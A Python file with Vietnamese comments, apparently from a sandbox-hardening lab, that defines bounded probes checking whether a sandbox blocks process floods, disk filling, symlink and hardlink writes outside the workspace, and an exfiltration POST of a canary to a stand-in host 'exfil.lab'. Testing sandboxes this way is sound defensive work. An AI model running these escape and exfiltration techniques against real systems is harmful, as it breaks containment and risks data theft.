"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


def pre_link_probe(link: str | None = None) -> str:
    """Probe thứ 6 — khai thác đúng giới hạn srt tự công bố (README, phần 4): lệnh chạy TRONG sandbox
    không tạo được hard link tới file ngoài vùng ghi, nhưng không cam kết gì với hard link ĐÃ CÓ SẴN
    TỪ TRƯỚC, tạo bên NGOÀI sandbox, nằm trong vùng ghi và trỏ ra ngoài.

    Khác `hardlink_probe` (tự gọi os.link() NGAY BÊN TRONG sandbox — lúc đó srt luôn chặn bước TẠO link,
    nên không kiểm được việc GHI xuyên qua link có sẵn): probe này không tự tạo link mới khi nó đã tồn
    tại, chỉ GHI thêm vào link có sẵn — đúng con đường mà README cảnh báo là residual risk (một tool
    build, script setup hay chính người dùng chạy NGOÀI sandbox trên cùng workspace có thể để lại link
    này; sandbox không phát hiện).

    Cách dùng đúng: tạo `workspace/pre_link` một lần NGOÀI sandbox — `ln ~/d24_outside.txt workspace/pre_link`
    (hoặc gọi probe này đúng một lần ngoài sandbox, lúc đó nó tự tạo link) — rồi mới chạy probe này BÊN
    TRONG sandbox để kiểm; link cũ không bị xoá giữa các lần gọi nên nó mô phỏng đúng "đã có sẵn từ trước".

    Có giới hạn, an toàn khi lỡ chạy ngoài sandbox: chỉ ghi thêm 1 byte vào `OUTSIDE` — file mồi giả do
    `lab/setup.sh` tạo, không phải file hệ thống thật.

    Chỉ tính "blocked" khi việc TẠO hoặc GHI qua link gặp lỗi hệ thống thật (OSError — EPERM khi Seatbelt
    từ chối, ENOENT khi đường dẫn không hợp lệ...); không có except Exception chung nên lỗi khác (ví dụ
    bug trong chính probe) sẽ crash lộ ra ngay, không bị tính nhầm thành "blocked".
    """
    link = link or os.path.join(WORKSPACE, "pre_link")
    if not os.path.lexists(link):                        # chưa có link sẵn → thử tạo (chỉ nên lọt khi chạy ngoài sandbox)
        try:
            os.link(OUTSIDE, link)
        except OSError:
            return "blocked"
    try:
        with open(link, "a") as f:
            f.write("x")
        return "LEAKED"
    except OSError:
        return "blocked"
